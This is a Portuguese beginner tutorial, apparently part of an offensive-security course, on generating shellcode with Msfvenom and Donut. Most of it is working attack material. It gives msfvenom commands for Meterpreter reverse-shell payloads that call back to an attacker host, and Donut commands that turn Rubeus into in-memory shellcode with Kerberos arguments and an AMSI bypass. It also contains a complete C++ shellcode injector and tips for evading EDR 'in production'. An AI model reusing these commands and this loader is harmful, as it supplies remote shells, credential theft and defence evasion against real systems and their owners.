# 📘 5.1 — Msfvenom vs Donut: Geração de Shellcode — Nível Iniciante

> **Objetivo:** Entender o que é shellcode, para que servem o Msfvenom e o Donut, como usar as principais flags de cada um, e por que ambos são **ferramentas de medição de referência** (não de evasão). Escrito para quem nunca ouviu falar de shellcode, de Meterpreter ou de Donut.

---

## 🧩 1. O Conceito (com suas palavras)

Um **shellcode** é um conjunto de **bytes** que representam **código executável** (instruções de máquina). Ele é usado em exploits e em malware para executar código arbitrário na memória. O shellcode não é um `.exe` nem uma `.dll`; é apenas uma **sequência de bytes** que você injeta em um processo.

Para gerar shellcode, existem duas ferramentas principais:

- **Msfvenom:** gera shellcode **do zero**, a partir de **modelos integrados** do Metasploit (ex: `windows/x64/meterpreter/reverse_tcp`). Ele cria o shellcode que se conecta de volta ao **listener** do Metasploit.
- **Donut:** converte um **binário existente** (`.exe`, `.dll` ou assembly `.NET`) em shellcode **independente de posição** (PIC). Ele é usado quando você já tem uma ferramenta `.NET` (como `Rubeus`, `SharpHound`, `Seatbelt`) e quer executá-la **na memória** de outro processo, sem tocar no disco.

**Por que isso importa para você?**
Porque, para testar qualquer técnica de evasão, você precisa de **shellcode para injetar**. O Msfvenom e o Donut são os **pontos de partida** mais comuns. **Mas atenção:** ambos são **facilmente detectados** por todos os antivírus/EDR modernos. Eles são usados como **referência** (para medir o quanto a sua técnica de evasão **melhora** a situação), não como **solução final**.

**Analogia:** O Msfvenom e o Donut são como **ferramentas de treino**. Elas geram um "alvo" que todo mundo conhece. Você usa esse alvo para **medir** o quanto a sua técnica de evasão é boa. Se a sua técnica **não** melhorar a detecção, você sabe que ela não funciona. Se melhorar, você sabe que está no caminho certo.

---

## 🧠 2. A Lógica: Como o Msfvenom e o Donut Funcionam (Passo a Passo)

### 2.1 Msfvenom — Gera Shellcode do Zero

O Msfvenom é um **gerador de payloads** do Metasploit. Ele pega um **template de shellcode** (ex: `windows/x64/meterpreter/reverse_tcp`) e o **preenche** com os seus parâmetros (`LHOST`, `LPORT`). O resultado é um **bloco de bytes** que, quando executado, se conecta ao seu listener.

**As principais flags:**

| Flag | Finalidade | Exemplo |
| :--- | :--- | :--- |
| `-p` | Nome do payload | `windows/x64/meterpreter/reverse_tcp` |
| `-f` | Formato de saída | `c`, `csharp`, `raw`, `exe`, `dll`, `python`, `powershell` |
| `-a` | Arquitetura | `x86`, `x64` |
| `--platform` | SO alvo | `windows`, `linux` |
| `LHOST` | IP de callback | `LHOST=192.168.1.10` |
| `LPORT` | Porta de callback | `LPORT=443` |
| `-e` | Codificador | `x64/xor`, `x86/shikata_ga_nai` |
| `-i` | Iterações do codificador | `-i 5` |
| `-b` | Bytes ruins a evitar | `'\x00\x0a\x0d'` |
| `-o` | Arquivo de saída | `-o payload.bin` |
| `-v` | Nome da variável (C/C#) | `-v shellcode` |
| `--list` | Listar opções | `--list payloads` |

**Staged vs. Stageless:**

| Tipo | Nomeação | Comportamento | Tamanho | Precisa de handler? |
| :--- | :--- | :--- | :--- | :--- |
| **Staged** | `meterpreter/reverse_tcp` | Baixa o **stage 2** do handler. | Pequeno | Sim (`msf multi/handler`). |
| **Stageless** | `meterpreter_reverse_tcp` | Totalmente **independente**. | Maior | Não. |

**Comandos comuns:**

```bash
# Shellcode raw como array C (x64 meterpreter staged)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.1 LPORT=443 -f c -v sc

# Saída binária raw (x64 stageless)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.10.1 LPORT=443 -f raw -o payload.bin

# Shellcode que executa calc.exe (sem C2, bom para testar injeção)
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin

# EXE standalone
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.10.1 LPORT=443 -f exe -o payload.exe

# DLL
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.10.1 LPORT=443 -f dll -o payload.dll

# Array C#
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.1 LPORT=443 -f csharp -v buf
```

### 2.2 Donut — Converte Binário em Shellcode

O **Donut** converte um **binário existente** (`.exe`, `.dll` ou assembly `.NET`) em **shellcode PIC** (position-independent code) que pode ser injetado em um processo remoto. Ele é usado quando você tem uma **ferramenta `.NET` funcionando** (ex: `Rubeus`, `SharpHound`) e quer executá-la **na memória** de outro processo, sem tocar no disco.

**As principais flags:**

| Flag | Finalidade | Valor |
| :--- | :--- | :--- |
| `-i` | Arquivo de entrada | `.exe`, `.dll`, `.NET assembly` |
| `-a` | Arquitetura | `1=x86`, `2=x64`, `3=x86+x64` |
| `-f` | Formato de saída | `1=raw`, `2=base64`, `3=C array`, `4=Ruby`, `5=Python`, `6=PowerShell`, `7=hex` |
| `-o` | Arquivo de saída | `loader.bin` (padrão) |
| `-e` | Criptografia | `1=none`, `2=RandomKey`, `3=Maru (XOR+Spritz)` |
| `-c` | Classe .NET a instanciar | `Namespace.ClassName` |
| `-m` | Método .NET a invocar | `MethodName` |
| `-p` | Parâmetros a passar | `"arg1 arg2"` |
| `-b` | Bypass de AMSI/WLDP | `1=none`, `2=abortar em caso de falha`, `3=continuar em caso de falha` |
| `-t` | Execução de thread | `1=CreateThread` (padrão), `2=fiber`, `4=event` |
| `-x` | Comportamento de saída | `1=ExitThread` (padrão), `2=ExitProcess` |
| `-n` | Nome do módulo (para .NET) | Substituir o nome do assembly CLR |
| `-s` | URL do servidor (para teste) | URL HTTP/HTTPS |

**Comandos comuns:**

```bash
# Converter PE em shellcode raw (o mais comum)
donut -i tool.exe -a 2 -o shellcode.bin

# Converter assembly .NET com classe/método de entrada
donut -i Rubeus.exe -a 2 -c Rubeus.Program -m Main -p "tgt /user:user /rc4:hash" -o rubeus_sc.bin

# Converter DLL em shellcode invocando o export
donut -i payload.dll -a 2 -m ExportFunctionName -o payload_sc.bin

# Com criptografia RandomKey (o loader ainda é detectado, mas os bytes do payload são ofuscados)
donut -i tool.exe -a 2 -e 2 -f 3 -o sc.c

# Saída em base64 (fácil de embutir em scripts)
donut -i tool.exe -a 2 -f 2 -o payload.b64

# Bypass de AMSI (best-effort)
donut -i tool.exe -a 2 -b 3 -o payload.bin
```

**Formatos de saída:**

| `-f` | Valor | Caso de uso |
| :--- | :--- | :--- |
| raw | 1 | Injeção direta via `VirtualAllocEx`/`WriteProcessMemory`. |
| base64 | 2 | Incorporação em scripts/PowerShell. |
| C array | 3 | Incorporação em injetor C/C++. |
| Python | 5 | Incorporação em carregador Python. |
| hex | 7 | Edição hexadecimal manual / carregadores personalizados. |

---

## 💻 3. O Código: Como Usar o Shellcode Gerado (Linha por Linha)

Aqui está um exemplo de **injetor** em C++ que usa o shellcode gerado (pelo Msfvenom ou pelo Donut).

```cpp
#include <windows.h>
#include <stdio.h>

// 1. O shellcode gerado (ex: pelo Msfvenom com -f c)
unsigned char shellcode[] = {
    0xFC, 0x48, 0x83, 0xE4, 0xF0, 0xE8, 0xC0, 0x00, 0x00, 0x00,
    // ... (o resto do shellcode)
};

int main() {
    // 2. Aloca memória com permissão RWX
    LPVOID pMem = VirtualAlloc(
        NULL,
        sizeof(shellcode),
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    // 3. Copia o shellcode para a memória
    RtlMoveMemory(pMem, shellcode, sizeof(shellcode));

    // 4. Cria uma thread para executar o shellcode
    HANDLE hThread = CreateThread(
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)pMem,
        NULL,
        0,
        NULL
    );

    // 5. Aguarda a thread terminar
    WaitForSingleObject(hThread, INFINITE);

    return 0;
}
```

**O que cada linha faz:**
- `unsigned char shellcode[] = { ... }` → o shellcode gerado (pelo Msfvenom ou Donut).
- `VirtualAlloc(..., PAGE_EXECUTE_READWRITE)` → aloca memória com permissão **RWX** (leitura, escrita, execução).
- `RtlMoveMemory(pMem, shellcode, sizeof(shellcode))` → copia o shellcode para a memória alocada.
- `CreateThread(..., (LPTHREAD_START_ROUTINE)pMem, ...)` → cria uma thread que executa o shellcode.
- `WaitForSingleObject(hThread, INFINITE)` → aguarda a thread terminar.

**Atenção:** o `VirtualAlloc` com `PAGE_EXECUTE_READWRITE` (RWX) é um **indicador clássico** de injeção de shellcode. Os EDRs detectam essa chamada. Em produção, use a técnica **RW → RX** (alocar como `PAGE_READWRITE`, copiar o shellcode, e depois `VirtualProtect` para `PAGE_EXECUTE_READ`).

---

## 🔬 4. O Teste (O Que Fazer para Provar que Entendeu)

1. **Gere um shellcode** com o Msfvenom:
   ```bash
   msfvenom -p windows/x64/exec CMD=calc.exe -f c -v sc
   ```
   O shellcode gerado executa `calc.exe` (a calculadora). É um teste **inofensivo**.
2. **Copie o shellcode** para o array `shellcode[]` do injetor.
3. **Compile e rode** o injetor. A calculadora deve abrir.
4. **Gere um shellcode** com o Donut:
   ```bash
   donut -i C:\Windows\System32\calc.exe -a 2 -o calc_sc.bin
   ```
5. **Converta o `calc_sc.bin`** para um array C (ou use `-f 3`).
6. **Compile e rode** o injetor com o shellcode do Donut. A calculadora deve abrir.
7. **Conclusão:** Se a calculadora abriu com os dois shellcodes, você **entendeu** o Msfvenom e o Donut.

---

## ⚠️ 5. O Que Pode Dar Errado (e Como Corrigir)

- **O shellcode não executa:** verifique se o `VirtualAlloc` foi bem-sucedido e se a memória está com permissão `PAGE_EXECUTE_READWRITE`.
- **O EDR bloqueia:** o Msfvenom e o Donut são **facilmente detectados** por todos os antivírus/EDR modernos. O shellcode do Msfvenom tem assinaturas desde 2012. O stub do Donut é bem conhecido. **Solução:** use as técnicas de evasão dos módulos seguintes (shellcode personalizado, criptografia, carregadores personalizados, syscalls indiretas).
- **A calculadora não abre (Msfvenom):** verifique se o `CMD=calc.exe` está correto e se o `-f c` gerou o array corretamente.

---

## 📚 6. Para Ir Além (O Que Estudar Depois)

- **Shellcode personalizado:** escreva o seu próprio shellcode (em assembly) para evitar assinaturas conhecidas.
- **Criptografia de shellcode:** use **XOR**, **AES**, **Speck** ou **RC4** (módulos 3.6 a 3.8) para criptografar o shellcode antes de injetar.
- **Carregadores personalizados:** escreva o seu próprio **loader** (em vez de usar o stub do Donut) para evitar a detecção.
- **Syscalls indiretas + unhooking:** remova os vetores de detecção comportamental (módulos 4.4 a 4.9).

